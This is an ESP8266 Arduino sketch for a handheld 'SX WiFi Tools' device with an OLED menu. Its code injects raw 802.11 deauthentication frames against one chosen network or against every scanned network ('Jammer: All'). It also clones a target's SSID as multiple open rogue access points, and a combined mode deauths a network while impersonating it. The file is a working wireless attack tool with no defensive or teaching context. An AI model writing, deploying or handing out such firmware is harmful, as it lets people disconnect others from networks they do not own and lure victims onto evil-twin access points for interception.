extern "C" {
#include "user_interface.h"
}

#include <ESP8266WiFi.h>
#include <Wire.h>
#include <Adafruit_GFX.h>
#include <Adafruit_SSD1306.h>

#define SCREEN_WIDTH 128
#define SCREEN_HEIGHT 64
#define OLED_RESET    -1
#define OLED_SDA      4
#define OLED_SCL      5

#define BTN_UP        12
#define BTN_DOWN      13
#define BTN_SELECT    14

#define MAX_NETWORKS  20
#define CLONE_COUNT   10

Adafruit_SSD1306 display(SCREEN_WIDTH, SCREEN_HEIGHT, &Wire, OLED_RESET);

uint8_t deauth_frame[26] = {
  0xC0, 0x00,
  0x00, 0x00,
  0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x00, 0x00,
  0x07, 0x00
};

struct Network {
  String ssid;
  uint8_t bssid[6];
  int32_t rssi;
  uint8_t channel;
  uint8_t encType;
};

Network networks[MAX_NETWORKS];
int networkCount = 0;
int selectedNetwork = -1;
int cloneCount = CLONE_COUNT;

enum MenuState {
  MENU_MAIN,
  MENU_SCAN,
  MENU_SELECT_TARGET,
  MENU_JAMMER_ALL,
  MENU_DEAUTH_TARGET,
  MENU_CLONE_AP,
  MENU_COMBINED,
  MENU_SETTINGS
};

MenuState currentMenu = MENU_MAIN;
int menuIndex = 0;
int scrollOffset = 0;

bool runningJammer = false;
bool runningDeauth = false;
bool runningClone = false;

unsigned long lastDeauthTime = 0;
unsigned long lastButtonTime = 0;
#define DEBOUNCE_MS 200

const char* mainMenuItems[] = {
  "Scan Networks",
  "Jammer: All",
  "Deauth Target",
  "Clone AP",
  "Combined Mode",
  "Settings"
};
const int mainMenuCount = 6;

void drawHeader(const char* title) {
  display.fillRect(0, 0, 128, 10, WHITE);
  display.setTextColor(BLACK);
  display.setTextSize(1);
  display.setCursor(2, 1);
  display.print(title);
  display.setTextColor(WHITE);
}

void drawFooter(const char* hint) {
  display.setCursor(0, 56);
  display.setTextSize(1);
  display.print(hint);
}

void displayMainMenu() {
  display.clearDisplay();
  drawHeader("SX WiFi Tools");
  int visibleItems = 5;
  for (int i = 0; i < visibleItems && (i + scrollOffset) < mainMenuCount; i++) {
    int idx = i + scrollOffset;
    if (idx == menuIndex) {
      display.fillRect(0, 11 + i * 9, 128, 9, WHITE);
      display.setTextColor(BLACK);
    } else {
      display.setTextColor(WHITE);
    }
    display.setCursor(2, 12 + i * 9);
    display.print(mainMenuItems[idx]);
    display.setTextColor(WHITE);
  }
  drawFooter("UP/DN:Nav  SEL:Enter");
  display.display();
}

void displayNetworkList() {
  display.clearDisplay();
  drawHeader("Select Target");
  int visibleItems = 5;
  for (int i = 0; i < visibleItems && (i + scrollOffset) < networkCount; i++) {
    int idx = i + scrollOffset;
    if (idx == menuIndex) {
      display.fillRect(0, 11 + i * 9, 128, 9, WHITE);
      display.setTextColor(BLACK);
    } else {
      display.setTextColor(WHITE);
    }
    display.setCursor(2, 12 + i * 9);
    String line = networks[idx].ssid;
    if (line.length() > 14) line = line.substring(0, 13) + "~";
    line += " " + String(networks[idx].rssi);
    display.print(line);
    display.setTextColor(WHITE);
  }
  drawFooter("SEL:Choose  Count:" + String(networkCount));
  display.display();
}

void displayStatus(const char* mode, const char* target, bool running) {
  display.clearDisplay();
  drawHeader("SX WiFi Tools");
  display.setCursor(0, 12);
  display.print("Mode: ");
  display.println(mode);
  display.print("Target: ");
  if (strlen(target) > 0) display.println(target);
  else display.println("All APs");
  display.print("Status: ");
  display.println(running ? "RUNNING" : "STOPPED");
  display.print("Nets: ");
  display.println(networkCount);
  drawFooter("SEL:Stop  UP:Back");
  display.display();
}

void displayCloneSettings() {
  display.clearDisplay();
  drawHeader("Clone AP Settings");
  display.setCursor(0, 12);
  display.print("Target: ");
  if (selectedNetwork >= 0) display.println(networks[selectedNetwork].ssid);
  else display.println("None");
  display.print("Clones: ");
  display.println(cloneCount);
  display.println("");
  display.println("UP/DN: Adjust count");
  display.println("SEL: Start cloning");
  display.display();
}

void scanNetworks() {
  display.clearDisplay();
  drawHeader("Scanning...");
  display.setCursor(0, 20);
  display.println("Please wait...");
  display.display();

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);

  int found = WiFi.scanNetworks(false, true);
  networkCount = min(found, MAX_NETWORKS);

  for (int i = 0; i < networkCount; i++) {
    networks[i].ssid = WiFi.SSID(i);
    uint8_t* b = WiFi.BSSID(i);
    memcpy(networks[i].bssid, b, 6);
    networks[i].rssi = WiFi.RSSI(i);
    networks[i].channel = WiFi.channel(i);
    networks[i].encType = WiFi.encryptionType(i);
  }

  WiFi.scanDelete();
}

void sendDeauthFrame(uint8_t* bssid, uint8_t channel) {
  wifi_set_channel(channel);
  memcpy(&deauth_frame[4], "\xFF\xFF\xFF\xFF\xFF\xFF", 6);
  memcpy(&deauth_frame[10], bssid, 6);
  memcpy(&deauth_frame[16], bssid, 6);
  wifi_send_pkt_freedom(deauth_frame, sizeof(deauth_frame), 0);
  deauth_frame[4] = bssid[0]; deauth_frame[5] = bssid[1];
  deauth_frame[6] = bssid[2]; deauth_frame[7] = bssid[3];
  deauth_frame[8] = bssid[4]; deauth_frame[9] = bssid[5];
  memcpy(&deauth_frame[10], "\xFF\xFF\xFF\xFF\xFF\xFF", 6);
  wifi_send_pkt_freedom(deauth_frame, sizeof(deauth_frame), 0);
}

void runJammerAll() {
  for (int i = 0; i < networkCount; i++) {
    for (int j = 0; j < 5; j++) {
      sendDeauthFrame(networks[i].bssid, networks[i].channel);
      delay(1);
    }
  }
}

void runDeauthTarget() {
  if (selectedNetwork < 0) return;
  for (int j = 0; j < 10; j++) {
    sendDeauthFrame(networks[selectedNetwork].bssid, networks[selectedNetwork].channel);
    delay(1);
  }
}

void startCloneAPs() {
  if (selectedNetwork < 0) return;
  WiFi.mode(WIFI_AP);
  for (int i = 0; i < cloneCount; i++) {
    String clonedSSID = networks[selectedNetwork].ssid;
    WiFi.softAP(clonedSSID.c_str(), "", networks[selectedNetwork].channel, 0);
    delay(50);
  }
}

bool btnUpPressed() {
  if (millis() - lastButtonTime < DEBOUNCE_MS) return false;
  if (digitalRead(BTN_UP) == LOW) {
    lastButtonTime = millis();
    return true;
  }
  return false;
}

bool btnDownPressed() {
  if (millis() - lastButtonTime < DEBOUNCE_MS) return false;
  if (digitalRead(BTN_DOWN) == LOW) {
    lastButtonTime = millis();
    return true;
  }
  return false;
}

bool btnSelectPressed() {
  if (millis() - lastButtonTime < DEBOUNCE_MS) return false;
  if (digitalRead(BTN_SELECT) == LOW) {
    lastButtonTime = millis();
    return true;
  }
  return false;
}

void handleMainMenu() {
  if (btnUpPressed()) {
    if (menuIndex > 0) menuIndex--;
    if (menuIndex < scrollOffset) scrollOffset--;
  }
  if (btnDownPressed()) {
    if (menuIndex < mainMenuCount - 1) menuIndex++;
    if (menuIndex >= scrollOffset + 5) scrollOffset++;
  }
  if (btnSelectPressed()) {
    switch (menuIndex) {
      case 0:
        scanNetworks();
        currentMenu = MENU_SCAN;
        menuIndex = 0;
        scrollOffset = 0;
        break;
      case 1:
        wifi_promiscuous_enable(1);
        runningJammer = true;
        currentMenu = MENU_JAMMER_ALL;
        break;
      case 2:
        if (networkCount == 0) scanNetworks();
        currentMenu = MENU_SELECT_TARGET;
        menuIndex = 0;
        scrollOffset = 0;
        break;
      case 3:
        if (networkCount == 0) scanNetworks();
        currentMenu = MENU_SELECT_TARGET;
        menuIndex = 0;
        scrollOffset = 0;
        runningClone = true;
        break;
      case 4:
        if (networkCount == 0) scanNetworks();
        currentMenu = MENU_SELECT_TARGET;
        menuIndex = 0;
        scrollOffset = 0;
        runningDeauth = true;
        runningClone = true;
        break;
      case 5:
        currentMenu = MENU_SETTINGS;
        break;
    }
  }
}

void handleScanMenu() {
  display.clearDisplay();
  drawHeader("Scan Complete");
  display.setCursor(0, 12);
  display.print("Found: ");
  display.print(networkCount);
  display.println(" networks");
  display.println("SEL: Back to menu");
  display.display();
  if (btnSelectPressed()) {
    currentMenu = MENU_MAIN;
    menuIndex = 0;
    scrollOffset = 0;
  }
}

void handleSelectTarget() {
  if (btnUpPressed()) {
    if (menuIndex > 0) menuIndex--;
    if (menuIndex < scrollOffset) scrollOffset--;
  }
  if (btnDownPressed()) {
    if (menuIndex < networkCount - 1) menuIndex++;
    if (menuIndex >= scrollOffset + 5) scrollOffset++;
  }
  if (btnSelectPressed()) {
    selectedNetwork = menuIndex;
    if (runningClone && !runningDeauth) {
      currentMenu = MENU_CLONE_AP;
    } else if (runningDeauth && !runningClone) {
      wifi_promiscuous_enable(1);
      currentMenu = MENU_DEAUTH_TARGET;
    } else if (runningDeauth && runningClone) {
      wifi_promiscuous_enable(1);
      startCloneAPs();
      currentMenu = MENU_COMBINED;
    } else {
      wifi_promiscuous_enable(1);
      currentMenu = MENU_DEAUTH_TARGET;
    }
  }
  if (btnUpPressed() && menuIndex == 0) {
    runningDeauth = false;
    runningClone = false;
    currentMenu = MENU_MAIN;
    menuIndex = 0;
    scrollOffset = 0;
  }
}

void handleJammerAll() {
  if (millis() - lastDeauthTime > 50) {
    runJammerAll();
    lastDeauthTime = millis();
  }
  displayStatus("JAMMER ALL", "", true);
  if (btnSelectPressed()) {
    wifi_promiscuous_enable(0);
    runningJammer = false;
    currentMenu = MENU_MAIN;
    menuIndex = 0;
    scrollOffset = 0;
  }
}

void handleDeauthTarget() {
  if (millis() - lastDeauthTime > 100) {
    runDeauthTarget();
    lastDeauthTime = millis();
  }
  String tgt = (selectedNetwork >= 0) ? networks[selectedNetwork].ssid : "None";
  displayStatus("DEAUTH", tgt.c_str(), true);
  if (btnSelectPressed()) {
    wifi_promiscuous_enable(0);
    runningDeauth = false;
    currentMenu = MENU_MAIN;
    menuIndex = 0;
    scrollOffset = 0;
  }
}

void handleCloneAP() {
  displayCloneSettings();
  if (btnUpPressed()) { if (cloneCount < 20) cloneCount++; }
  if (btnDownPressed()) { if (cloneCount > 1) cloneCount--; }
  if (btnSelectPressed()) {
    startCloneAPs();
    display.clearDisplay();
    drawHeader("Cloning Active");
    display.setCursor(0, 12);
    display.print("SSID: ");
    display.println(networks[selectedNetwork].ssid);
    display.print("Clones: ");
    display.println(cloneCount);
    display.println("Status: RUNNING");
    drawFooter("SEL: Stop");
    display.display();
    while (!btnSelectPressed()) delay(100);
    WiFi.softAPdisconnect(true);
    runningClone = false;
    currentMenu = MENU_MAIN;
    menuIndex = 0;
    scrollOffset = 0;
  }
}

void handleCombined() {
  if (millis() - lastDeauthTime > 100) {
    runDeauthTarget();
    lastDeauthTime = millis();
  }
  String tgt = (selectedNetwork >= 0) ? networks[selectedNetwork].ssid : "None";
  displayStatus("COMBINED", tgt.c_str(), true);
  if (btnSelectPressed()) {
    wifi_promiscuous_enable(0);
    WiFi.softAPdisconnect(true);
    runningDeauth = false;
    runningClone = false;
    currentMenu = MENU_MAIN;
    menuIndex = 0;
    scrollOffset = 0;
  }
}

void handleSettings() {
  display.clearDisplay();
  drawHeader("Settings");
  display.setCursor(0, 12);
  display.print("Clone Count: ");
  display.println(cloneCount);
  display.println("UP/DN: Adjust");
  display.println("SEL: Back");
  display.display();
  if (btnUpPressed()) { if (cloneCount < 20) cloneCount++; }
  if (btnDownPressed()) { if (cloneCount > 1) cloneCount--; }
  if (btnSelectPressed()) {
    currentMenu = MENU_MAIN;
    menuIndex = 0;
    scrollOffset = 0;
  }
}

void setup() {
  Serial.begin(115200);
  Wire.begin(OLED_SDA, OLED_SCL);
  display.begin(SSD1306_SWITCHCAPVCC, 0x3C);
  display.clearDisplay();
  display.setTextColor(WHITE);
  display.setTextSize(1);

  pinMode(BTN_UP, INPUT_PULLUP);
  pinMode(BTN_DOWN, INPUT_PULLUP);
  pinMode(BTN_SELECT, INPUT_PULLUP);

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);

  display.clearDisplay();
  display.setCursor(10, 20);
  display.setTextSize(2);
  display.println("SX WiFi");
  display.setCursor(20, 40);
  display.println("Tools");
  display.display();
  delay(2000);
  display.setTextSize(1);
}

void loop() {
  switch (currentMenu) {
    case MENU_MAIN:
      displayMainMenu();
      handleMainMenu();
      break;
    case MENU_SCAN:
      handleScanMenu();
      break;
    case MENU_SELECT_TARGET:
      displayNetworkList();
      handleSelectTarget();
      break;
    case MENU_JAMMER_ALL:
      handleJammerAll();
      break;
    case MENU_DEAUTH_TARGET:
      handleDeauthTarget();
      break;
    case MENU_CLONE_AP:
      handleCloneAP();
      break;
    case MENU_COMBINED:
      handleCombined();
      break;
    case MENU_SETTINGS:
      handleSettings();
      break;
  }
  delay(10);
}
